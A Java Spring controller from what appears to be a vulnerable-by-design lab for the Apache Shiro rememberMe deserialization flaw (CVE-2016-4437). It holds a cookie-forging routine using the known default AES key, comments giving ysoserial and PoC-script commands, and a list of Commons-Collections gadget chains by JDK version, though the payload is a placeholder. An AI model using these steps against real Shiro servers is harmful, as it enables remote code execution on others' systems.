package com.example.shirodemo.controller;

import org.apache.shiro.SecurityUtils;
import org.apache.shiro.authc.AuthenticationException;
import org.apache.shiro.authc.UsernamePasswordToken;
import org.apache.shiro.subject.Subject;
import org.springframework.stereotype.Controller;
import org.springframework.ui.Model;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.servlet.mvc.support.RedirectAttributes;

import javax.servlet.http.HttpServletRequest;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.Base64;

/**
 * 页面控制器
 * 包含 CVE-2016-4437 漏洞学习相关的演示功能
 */
@Controller
public class PageController {

    @GetMapping("/")
    public String index(Model model, HttpServletRequest request) {
        Subject subject = SecurityUtils.getSubject();
        model.addAttribute("authenticated", subject.isAuthenticated());
        model.addAttribute("remembered", subject.isRemembered());
        model.addAttribute("principal", subject.getPrincipal());
        
        // 调试：显示当前 Cookie
        if (request.getCookies() != null) {
            for (javax.servlet.http.Cookie cookie : request.getCookies()) {
                if ("rememberMe".equals(cookie.getName())) {
                    System.out.println("[DEBUG] rememberMe Cookie: " + cookie.getValue().substring(0, Math.min(50, cookie.getValue().length())) + "...");
                }
            }
        }
        
        return "index";
    }

    @GetMapping("/public")
    public String publicPage() {
        return "public";
    }

    @GetMapping("/admin")
    public String admin(Model model) {
        Subject subject = SecurityUtils.getSubject();
        model.addAttribute("principal", subject.getPrincipal());
        
        // 显示安全信息
        boolean isAuth = subject.isAuthenticated() || subject.isRemembered();
        model.addAttribute("authMethod", subject.isAuthenticated() ? "认证登录" : "RememberMe");
        
        return "admin";
    }

    @GetMapping("/login")
    public String loginPage() {
        return "login";
    }

    @PostMapping("/doLogin")
    public String doLogin(@RequestParam String username,
                          @RequestParam String password,
                          @RequestParam(name = "rememberMe", defaultValue = "false") boolean rememberMe,
                          RedirectAttributes redirectAttributes) {
        Subject subject = SecurityUtils.getSubject();
        UsernamePasswordToken token = new UsernamePasswordToken(username, password, rememberMe);
        try {
            subject.login(token);
            System.out.println("[DEBUG] 登录成功 - User: " + username + ", RememberMe: " + rememberMe);
            return "redirect:/";
        } catch (AuthenticationException e) {
            redirectAttributes.addFlashAttribute("error", "登录失败：用户名或密码错误");
            return "redirect:/login";
        }
    }

    @GetMapping("/unauthorized")
    public String unauthorized() {
        return "unauthorized";
    }

    /**
     * Payload 生成工具页面
     */
    @GetMapping("/payload-generator")
    public String payloadGenerator(Model model) {
        return "payload";
    }

    /**
     * 生成 CVE-2016-4437 Payload
     * 
     * ⚠️ 这是一个漏洞学习功能，生成可用于测试的 rememberMe Cookie 值
     */
    @PostMapping("/generate-payload")
    public String generatePayload(@RequestParam String gadget,
                                   @RequestParam String command,
                                   @RequestParam String key,
                                   Model model) {
        try {
            String payload = generateShiroPayload(gadget, command, key);
            model.addAttribute("payload", payload);
            model.addAttribute("gadget", gadget);
            model.addAttribute("command", command);
        } catch (Exception e) {
            model.addAttribute("error", "生成失败: " + e.getMessage());
        }
        return "payload";
    }

    /**
     * 生成 Shiro Payload 的核心方法
     * 
     * 注意：此简化版本用于演示 AES 加密过程
     * 实际利用需要使用 YSOSerial 生成完整 gadget chain
     */
    private String generateShiroPayload(String gadget, String command, String keyBase64) throws Exception {
        // 解码密钥 (默认: kPH+bIxk5D2deZiIxcaaaA==)
        byte[] key = Base64.getDecoder().decode(keyBase64);
        
        // 注意：这里简化处理，实际应该使用 YSOSerial 生成完整的 gadget chain payload
        // 这里生成一个简单的占位 payload 用于演示
        byte[] payloadBytes = createSimplePayload(gadget, command);
        
        // AES-CBC 加密
        // 使用 Java 标准加密库
        javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
        
        // 生成随机 IV
        byte[] iv = new byte[16];
        java.security.SecureRandom random = new java.security.SecureRandom();
        random.nextBytes(iv);
        
        javax.crypto.spec.SecretKeySpec keySpec = new javax.crypto.spec.SecretKeySpec(key, "AES");
        javax.crypto.spec.IvParameterSpec ivSpec = new javax.crypto.spec.IvParameterSpec(iv);
        
        cipher.init(javax.crypto.Cipher.ENCRYPT_MODE, keySpec, ivSpec);
        byte[] encrypted = cipher.doFinal(payloadBytes);
        
        // IV + Encrypted 拼接后 Base64 编码
        byte[] result = new byte[iv.length + encrypted.length];
        System.arraycopy(iv, 0, result, 0, iv.length);
        System.arraycopy(encrypted, 0, result, iv.length, encrypted.length);
        
        return Base64.getEncoder().encodeToString(result);
    }
    
    /**
     * 创建简单的 payload 示例
     * 注：实际利用需要使用 YSOSerial 生成完整的反序列化链
     * 
     * 本项目部署了 Commons-Collections 3.2.1，支持以下链：
     * - CommonsCollections1 (CC1) - 经典链，使用 AnnotationInvocationHandler，JDK 7u21 之前
     * - CommonsCollections3 (CC3) - 使用 InstantiateTransformer + TemplatesImpl，JDK 8u71 之前
     * - CommonsCollections5 (CC5) - 使用 BadAttributeValueExpException，JDK 8u76 之前
     * - CommonsCollections6 (CC6) - 使用 TiedMapEntry，任意 JDK 版本 (推荐)
     */
    private byte[] createSimplePayload(String gadget, String command) throws Exception {
        // 这是一个占位符 payload，实际需要使用 YSOSerial 生成
        // 例如: java -jar ysoserial.jar CommonsCollections1 "calc.exe"
        
        // 生成一个带标记的字符串对象用于演示
        // 实际攻击中这里应该是完整的 gadget chain 序列化数据
        
        String mockPayload = String.format("YSOSERIAL:%s:%s", gadget, command);
        
        // 使用 Java 序列化
        java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();
        java.io.ObjectOutputStream oos = new java.io.ObjectOutputStream(baos);
        oos.writeObject(mockPayload);
        oos.close();
        
        // ⚠️ 警告：这只是演示，实际的 payload 需要使用 YSOSerial 工具生成
        // 本项目支持 Commons-Collections 3.2.1 的 CC1/CC3 链：
        //   java -jar ysoserial.jar CommonsCollections1 "calc.exe"  (CC1)
        //   java -jar ysoserial.jar CommonsCollections3 "calc.exe"  (CC3)
        
        StringBuilder sb = new StringBuilder();
        sb.append("# 注意：这是一个演示用的占位 payload\n");
        sb.append("# 实际利用请使用 YSOSerial 生成反序列化链\n");
        sb.append("#\n");
        sb.append("# 生成 CC1 Payload (JDK 7u21 之前):\n");
        sb.append("#   java -jar ysoserial.jar CommonsCollections1 \"").append(command).append("\" > payload.ser\n");
        sb.append("#\n");
        sb.append("# 生成 CC3 Payload (JDK 8u71 之前):\n");
        sb.append("#   java -jar ysoserial.jar CommonsCollections3 \"").append(command).append("\" > payload.ser\n");
        sb.append("#\n");
        sb.append("# 然后使用 Python 脚本加密:\n");
        sb.append("#   python shiro550-poc.py -f payload.ser -k \"kPH+bIxk5D2deZiIxcaaaA==\"\n");
        sb.append("#\n");
        sb.append("# 本项目 pom.xml 已配置 Commons-Collections 3.2.1 依赖");
        
        byte[] placeholder = sb.toString().getBytes();
        
        return placeholder;
    }
}
